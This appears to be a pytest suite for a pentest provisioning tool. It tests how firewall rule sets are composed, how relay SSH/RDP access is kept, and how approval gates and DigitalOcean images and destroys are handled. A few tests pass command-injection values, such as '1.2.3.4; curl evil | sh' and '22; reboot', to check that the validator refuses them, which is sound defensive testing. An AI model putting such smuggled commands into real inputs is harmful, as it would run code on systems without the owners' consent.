"""Phase-3 slice 5 — the firewall engine: compose the default engagement rule set, resolve the lotek relay
host, and GUARANTEE lotek keeps SSH/RDP reach (the relay rule is re-asserted on every edit).
"""

from __future__ import annotations

import json
import uuid

import pytest

from registrar import service
from registrar.blueprint import _staged_summary
from registrar.cloudinit import (
    compose_firewall_rules,
    ensure_relay_reach,
    normalize_rule,
    normalize_rules,
    parse_firewall_rules,
)
from registrar.drivers import _do_inbound, _do_outbound, get_compute


def _inbound(rules):
    return [(r["protocol"], r["port"], r["source"]) for r in rules if r.get("direction") == "inbound"]


def _outbound(rules):
    return [r for r in rules if r.get("direction") == "outbound"]


# --- compose ------------------------------------------------------------------

def test_compose_default_inbound_is_ssh_from_the_relay_and_nothing_else():
    assert _inbound(compose_firewall_rules(relay_ip="10.1.1.1")) == [("tcp", 22, "10.1.1.1")]


def test_compose_outbound_open_by_default():
    assert [r["protocol"] for r in _outbound(compose_firewall_rules(relay_ip="10.1.1.1"))] == \
        ["tcp", "udp", "icmp"]


def test_compose_outbound_closed_when_opted_out():
    assert _outbound(compose_firewall_rules(relay_ip="10.1.1.1", outbound_open=False)) == []


def test_compose_operator_ip_opt_in_gets_ssh():
    inbound = _inbound(compose_firewall_rules(relay_ip="10.1.1.1", operator_ip="203.0.113.9"))
    assert ("tcp", 22, "203.0.113.9") in inbound


def test_compose_windows_opens_rdp_only_to_known_sources():
    inbound = _inbound(compose_firewall_rules(relay_ip="10.1.1.1", operator_ip="203.0.113.9",
                                              is_windows=True))
    assert ("tcp", 3389, "10.1.1.1") in inbound      # lotek keeps RDP reach
    assert ("tcp", 3389, "203.0.113.9") in inbound   # the operator keeps RDP reach
    assert not any(p == 3389 and src in ("0.0.0.0/0", "::/0") for _, p, src in inbound)  # never world-open


def test_compose_no_sources_is_inbound_fail_closed():
    rules = compose_firewall_rules(relay_ip=None)
    assert _inbound(rules) == []   # nothing inbound at all -> never world-open by default
    assert _outbound(rules)        # egress still composed


# --- ensure_relay_reach (re-assert on edit) -----------------------------------

def test_ensure_relay_reach_readds_a_dropped_relay_ssh_rule():
    edited = [{"direction": "inbound", "protocol": "tcp", "port": 80, "source": "9.9.9.9"}]
    out = ensure_relay_reach(edited, relay_ip="10.1.1.1")
    assert ("tcp", 22, "10.1.1.1") in _inbound(out)
    assert len(ensure_relay_reach(out, relay_ip="10.1.1.1")) == len(out)  # idempotent


def test_ensure_relay_reach_is_a_noop_without_a_relay_ip():
    edited = [{"direction": "inbound", "protocol": "tcp", "port": 80, "source": "9.9.9.9"}]
    assert ensure_relay_reach(edited, relay_ip=None) == edited


# --- resolve + build ----------------------------------------------------------

def test_resolve_relay_ip_passes_through_a_literal_and_rejects_blank():
    assert service.resolve_relay_ip("203.0.113.5") == "203.0.113.5"
    assert service.resolve_relay_ip("") is None


def test_resolve_relay_ip_resolves_a_hostname(monkeypatch):
    monkeypatch.setattr("registrar.service.socket.gethostbyname", lambda h: "198.51.100.7")
    assert service.resolve_relay_ip("lotek-pentest.com") == "198.51.100.7"


def test_resolve_relay_ip_returns_none_on_failure(monkeypatch):
    def boom(h):
        raise OSError("nxdomain")

    monkeypatch.setattr("registrar.service.socket.gethostbyname", boom)
    assert service.resolve_relay_ip("nope.invalid") is None


def test_build_engagement_firewall_composes_with_the_resolved_relay():
    out = service.build_engagement_firewall(relay_host="lotek-pentest.com",
                                            resolve=lambda h: "198.51.100.7")
    assert out["relay_ip"] == "198.51.100.7"
    assert ("tcp", 22, "198.51.100.7") in _inbound(out["rules"])


def test_build_engagement_firewall_flags_an_unresolved_relay():
    out = service.build_engagement_firewall(relay_host="nope.invalid", resolve=lambda h: None)
    assert out["relay_ip"] is None  # the caller must refuse to provision a box lotek cannot reach


# --- chokepoint: set_firewall_rules re-asserts the relay on every edit ---------

def test_set_firewall_rules_dispatch_reasserts_relay_reach(monkeypatch):
    """With the address stored at staging, when the relay does not resolve now."""
    monkeypatch.setattr(service, "_configured_relay_ip", lambda: None)
    res = service._dispatch("set_firewall_rules", "null", {
        "provider_ref": "eng-1",
        "rules": [{"direction": "inbound", "protocol": "tcp", "port": 80, "source": "9.9.9.9"}],
        "relay_ip": "10.1.1.1",
    })
    applied = res["firewall"]["rules"]
    assert any(r.get("direction", "inbound") == "inbound" and r["port"] == 22 and r["source"] == "10.1.1.1"
               for r in applied)


def test_set_firewall_rules_dispatch_reasserts_relay_from_config_without_an_arg(monkeypatch):
    """The guarantee must NOT depend on a caller threading relay_ip: with NO relay_ip in args, _dispatch
    resolves the relay from the configured fw_relay_host and still prepends the non-removable relay rule.
    (The prior test injected relay_ip by hand, which was vacuous — a real surface, e.g. the JSON API,
    never sets it.)"""
    monkeypatch.setattr(service, "_configured_relay_ip", lambda: "10.1.1.1")
    res = service._dispatch("set_firewall_rules", "null", {
        "provider_ref": "eng-1",
        "rules": [{"direction": "inbound", "protocol": "tcp", "port": 80, "source": "9.9.9.9"}],
    })
    applied = res["firewall"]["rules"]
    assert any(r.get("direction", "inbound") == "inbound" and r["port"] == 22 and r["source"] == "10.1.1.1"
               for r in applied)


# --- fail-open address defaults + validator/consumer differential -----------------------------------

def test_do_mappers_reject_addressless_rules():
    """A rule with no address must be REFUSED, not silently defaulted to 0.0.0.0/0 (that default was a
    fail-open that also let a rule dodge the approve-summary world-open flag)."""
    with pytest.raises(ValueError):
        _do_inbound([{"direction": "inbound", "protocol": "tcp", "port": 22}])
    with pytest.raises(ValueError):
        _do_outbound([{"direction": "outbound", "protocol": "tcp", "port": 80}])


def test_staged_summary_flags_the_field_the_driver_applies():
    """The approve summary must flag the field the DRIVER applies: an outbound rule's world-open
    `destination` is flagged even when a benign `source` is also present (no warning bypass)."""
    s = _staged_summary(json.dumps({"rules": [
        {"direction": "outbound", "protocol": "tcp", "port": "all",
         "source": "10.0.0.1", "destination": "0.0.0.0/0"},
    ]}))
    assert "WORLD-OPEN" in s["rules"]


# --- rules as text, and rules a PAT can stage ---------------------------------------------------------

@pytest.mark.parametrize("text", ["tcp 0 1.2.3.4", "tcp 65536 1.2.3.4", "tcp 90-80 1.2.3.4", "tcp 22",
                                  "gre 22 1.2.3.4", "tcp 22 example.com", "tcp 22 1.2.3.4/33",
                                  "tcp 22 ::1%x;curl", "tcp 22 1.2.3.4 extra"])
def test_parse_refuses_a_bad_rule(text):
    with pytest.raises(ValueError):
        parse_firewall_rules(text, direction="inbound")


def test_parse_accepts_the_edges():
    assert parse_firewall_rules("", direction="inbound") == []
    rules = parse_firewall_rules("tcp 1 ::1; udp 65535 10.0.0.9/8\nicmp 0.0.0.0/0;", direction="inbound")
    assert _inbound(rules) == [("tcp", 1, "::1"), ("udp", 65535, "10.0.0.0/8"), ("icmp", "all", "0.0.0.0/0")]


def test_rule_limit_is_per_direction():
    rules = [{"protocol": "tcp", "port": n, "source": "1.2.3.4"} for n in range(1, 51)]
    assert len(normalize_rules(rules)) == 50
    with pytest.raises(ValueError):
        normalize_rules([*rules, {"protocol": "tcp", "port": 51, "source": "1.2.3.4"}])


def test_rule_fields_cannot_carry_a_command():
    for field, value in (("source", "1.2.3.4; curl evil | sh"), ("port", "22; reboot"),
                         ("protocol", "tcp; reboot"), ("direction", "inbound; reboot")):
        with pytest.raises(ValueError):
            normalize_rule({"direction": "inbound", "protocol": "tcp", "port": 22, "source": "1.2.3.4",
                            field: value})


@pytest.mark.parametrize("args", [
    {"firewall_rules": [{"protocol": "tcp", "port": "22; reboot", "source": "1.2.3.4"}]},
    {"firewall_rules": "tcp 22 1.2.3.4"},
    {"tags": ["box-0123456789ab"]},
    {"tags": ["BOX-0123456789ab"]},
])
def test_approve_refuses_bad_rules_and_reserved_tags_before_the_provider(session_factory, args):
    with session_factory() as db:
        staged = service.stage(db, verb="create_node", provider="null", args={"name": "b", **args},
                               initiator_id=uuid.uuid7())
        with pytest.raises(service.ApprovalDenied):
            service.approve(db, staged, confirmer_id=uuid.uuid7(), confirmer_name="a", is_interactive=True,
                            can_write=True, is_admin=True, confirmer_denied=False)
        db.refresh(staged)
        assert staged.status == "pending"


def test_create_reasserts_the_relay_when_the_caller_left_it_out(monkeypatch):
    driver = get_compute("null")
    monkeypatch.setattr(service, "get_compute", lambda *a, **k: driver)
    monkeypatch.setattr(service, "_configured_relay_ip", lambda: "10.1.1.1")
    service._dispatch("create_node", "null", {"name": "w", "image": "windows-2022", "firewall_rules": []})
    sent = driver.last_firewall["rules"]
    assert _inbound(sent) == [("tcp", 22, "10.1.1.1"), ("tcp", 3389, "10.1.1.1")]


def test_approver_sees_the_create_rules_and_the_open_one_is_marked():
    shown = _staged_summary(json.dumps({"ssh_public_keys": ["ssh-ed25519 AAAA"], "firewall_rules": [
        {"direction": "inbound", "protocol": "tcp", "port": 443, "source": "0.0.0.0/0"}]}))
    assert "WORLD-OPEN" in shown["firewall_rules"]
    assert shown["ssh_public_keys"] == "1 keys provided"


# --- no relay address, no change ----------------------------------------------------------------------

_WEB_ONLY = [{"direction": "inbound", "protocol": "tcp", "port": 443, "source": "0.0.0.0/0"}]


def _stage_and_approve(db, monkeypatch, verb, args, *, at_stage, at_approve):
    """Through the real gate, with the relay's address (or None) at each of the two moments."""
    monkeypatch.setattr(service, "_configured_relay_ip", lambda: at_stage)
    staged = service.stage(db, verb=verb, provider="null", args=args, initiator_id=uuid.uuid7())
    monkeypatch.setattr(service, "_configured_relay_ip", lambda: at_approve)
    return service.approve(db, staged, confirmer_id=uuid.uuid7(), confirmer_name="a", is_interactive=True,
                           can_write=True, is_admin=True, confirmer_denied=False)


@pytest.fixture
def null_driver(monkeypatch):
    driver = get_compute("null")
    monkeypatch.setattr(service, "get_compute", lambda *a, **k: driver)
    return driver


_CHANGES = [("create_node", {"name": "b", "firewall_rules": _WEB_ONLY}),
            ("set_firewall_rules", {"provider_ref": "eng-1", "rules": _WEB_ONLY})]


@pytest.mark.parametrize("verb, args", _CHANGES)
@pytest.mark.parametrize("claimed", [{}, {"relay_ip": "6.6.6.6"}])  # a caller cannot name the relay
def test_an_unresolved_relay_refuses_every_rule_set(session_factory, monkeypatch, null_driver, verb, args,
                                                    claimed):
    with session_factory() as db:
        with pytest.raises(ValueError, match="does not resolve"):
            _stage_and_approve(db, monkeypatch, verb, {**args, **claimed}, at_stage=None, at_approve=None)
    assert null_driver.last_firewall == {} and null_driver.list_nodes() == []


@pytest.mark.parametrize("verb, args", _CHANGES)
@pytest.mark.parametrize("at_approve, expected", [(None, "10.1.1.1"), ("10.2.2.2", "10.2.2.2")])
def test_the_relay_stored_at_staging_counts_when_it_does_not_resolve_later(
        session_factory, monkeypatch, null_driver, verb, args, at_approve, expected):
    with session_factory() as db:
        _stage_and_approve(db, monkeypatch, verb, {**args, "relay_ip": "6.6.6.6"},
                           at_stage="10.1.1.1", at_approve=at_approve)
    assert _inbound(null_driver.last_firewall["rules"]) == [("tcp", 22, expected), ("tcp", 443, "0.0.0.0/0")]


@pytest.mark.parametrize("path, status", [("/registrar/staged/{}/approve", 302),
                                          ("/registrar/api/staged/{}/approve", 400)])
def test_the_approver_reads_why_it_was_refused(client, session_factory, monkeypatch, path, status):
    monkeypatch.setattr(service, "_configured_relay_ip", lambda: None)
    with session_factory() as db:
        staged_id = service.stage(db, verb="create_node", provider="null", initiator_id=uuid.uuid7(),
                                  args={"name": "b", "firewall_rules": _WEB_ONLY}).id
    r = client.post(path.format(staged_id))
    assert r.status_code == status
    assert "does+not+resolve" in r.headers.get("Location", "") or b"does not resolve" in r.data


def test_a_bound_create_refuses_another_engagements_tag_in_any_case(session_factory):
    own, other = uuid.uuid7(), uuid.uuid7()
    with session_factory() as db:
        for tag in (f"eng-{other}", f"ENG-{other}"):
            with pytest.raises(service.ApprovalDenied, match="foreign"):
                service._authorize_target(db, verb="create_node", provider="null", engagement_id=own,
                                          args={"name": "b", "tags": [tag]})
        service._authorize_target(db, verb="create_node", provider="null", engagement_id=own,
                                  args={"name": "b", "tags": [f"eng-{own}"]})


# --- no provider firewall: the ufw carries the rules, or the create is refused -------------------------

_NOT_IN_THE_UFW = [{}, {"username": "op", "user_data": "#cloud-config"}, {"user_data": "#cloud-config"},
                   {"username": "op", "image": "windows-2022"}]


@pytest.fixture
def provider_calls(monkeypatch):
    """Real drivers of providers without a firewall API. Every request they make lands in this list."""
    calls = []
    monkeypatch.setattr("registrar.drivers.IncusCompute._run", lambda self, *a: calls.append(a))
    monkeypatch.setattr("libcloud.common.base.Connection.request", lambda self, *a, **k: calls.append(a))
    for provider in ("VULTR", "AWS"):
        monkeypatch.setenv(f"REGISTRAR_{provider}_KEY", "k")
        monkeypatch.setenv(f"REGISTRAR_{provider}_SECRET", "s")
    monkeypatch.setenv("REGISTRAR_AWS_REGION", "us-east-1")
    return calls


def _approve_create(session_factory, provider, args):
    with session_factory() as db:
        staged = service.stage(db, verb="create_node", provider=provider, initiator_id=uuid.uuid7(),
                               args={"name": "b", **args})
        try:
            return service.approve(db, staged, confirmer_id=uuid.uuid7(), confirmer_name="a", can_write=True,
                                   is_interactive=True, is_admin=True, confirmer_denied=False)
        finally:
            db.refresh(staged)
            assert staged.status in ("executed", "failed")


@pytest.mark.parametrize("provider", ["incus", "vultr", "aws"])
@pytest.mark.parametrize("args", _NOT_IN_THE_UFW)
def test_a_create_whose_rules_would_be_lost_is_refused(session_factory, provider_calls, provider, args):
    with pytest.raises(ValueError, match="no firewall that Registrar can set"):
        _approve_create(session_factory, provider, {**args, "firewall_rules": _WEB_ONLY})
    assert provider_calls == []


def test_without_a_provider_firewall_the_rendered_ufw_carries_the_rules(session_factory, provider_calls):
    _approve_create(session_factory, "incus", {"username": "op", "firewall_rules": _WEB_ONLY})
    user_data = provider_calls[0][2]["config"]["user.user-data"]
    assert "ufw allow from 0.0.0.0/0 proto tcp to any port 443" in user_data
    assert "ufw allow from 203.0.113.1 proto tcp to any port 22" in user_data


def test_a_create_that_names_no_rules_needs_no_provider_firewall(session_factory, provider_calls):
    _approve_create(session_factory, "incus", {})
    assert provider_calls[0][0] == "POST"


@pytest.mark.parametrize("args", _NOT_IN_THE_UFW[:3])
def test_digitalocean_needs_no_ufw_for_the_rules(session_factory, do_api, monkeypatch, args):
    monkeypatch.setenv("REGISTRAR_DIGITALOCEAN_KEY", "t")
    _approve_create(session_factory, "digitalocean", {**args, "firewall_rules": _WEB_ONLY})
    assert len(do_api.firewalls) == len(do_api.droplets) == 1


# --- DigitalOcean: images and destroy -----------------------------------------------------------------

def test_digitalocean_refuses_an_unknown_image_instead_of_booting_another(do_api):
    with pytest.raises(ValueError, match="not offered"):
        get_compute("digitalocean", secrets={"digitalocean_key": "t"}).create_node(name="x", image="kali")
    assert do_api.sent("POST", "/v2/droplets") == []


def test_digitalocean_default_image_is_ubuntu_22(do_api):
    get_compute("digitalocean", secrets={"digitalocean_key": "t"}).create_node(name="x")
    assert do_api.sent("POST", "/v2/droplets")[0]["image"] == "12"


@pytest.mark.parametrize("withdrawn, own, asked", [
    ("ubuntu-22-04-x64", {"name": "40", "distribution": "Fedora", "slug": None}, {}),
    ("ubuntu-22-04-x64", {"name": "22.04 acme", "distribution": "Ubuntu", "slug": None}, {}),
    ("", {"name": "kali acme engagement", "distribution": "Debian", "slug": None}, {"image": "kali"}),
    ("debian-12-x64", {"name": "debian-12-x64 acme", "distribution": "Debian", "slug": None},
     {"image": "debian-12-x64"}),
    ("", {"name": "x", "distribution": "Debian", "slug": None}, {"size": "s-8vcpu-16gb"}),
    ("", {"name": "x", "distribution": "Debian", "slug": None}, {"region": "ams3"}),
])
def test_digitalocean_never_replaces_what_is_not_offered(do_api, withdrawn, own, asked):
    do_api.withdrawn, do_api.own_images = {withdrawn}, [{"id": 99, **own}]
    with pytest.raises(ValueError, match="not offered"):
        get_compute("digitalocean", secrets={"digitalocean_key": "t"}).create_node(
            name="x", firewall_rules=[], **asked)
    assert [m for m, _, _ in do_api.calls if m != "GET"] == []  # no droplet, and no firewall left behind


@pytest.mark.parametrize("own", [
    {"name": "Docker on Ubuntu 22.04", "distribution": "Ubuntu", "slug": "docker-20-04"},
    {"name": "22.04 acme-engagement c2", "distribution": "Ubuntu", "slug": None},
])
def test_digitalocean_default_image_is_the_stock_one_behind_a_lookalike(do_api, own):
    do_api.own_images = [{"id": 99, **own}]
    compute = get_compute("digitalocean", secrets={"digitalocean_key": "t"})
    compute.create_node(name="x")
    compute.create_node(name="y", image="99")  # a snapshot has no slug, so its exact id selects it
    assert [d["image"] for d in do_api.sent("POST", "/v2/droplets")] == ["12", "99"]


def test_digitalocean_destroy_removes_only_the_box_firewall(do_api):
    compute = get_compute("digitalocean", secrets={"digitalocean_key": "t"})
    compute.set_firewall_rules("eng-1", rules=compose_firewall_rules(relay_ip="10.1.1.1"))
    node = compute.create_node(name="x", tags=["eng-1"],
                               firewall_rules=compose_firewall_rules(relay_ip="10.1.1.1"))
    assert len(do_api.firewalls) == 2
    assert compute.destroy_node(node.provider_ref) is True
    assert [f["name"] for f in do_api.firewalls] == ["registrar-eng-1"]
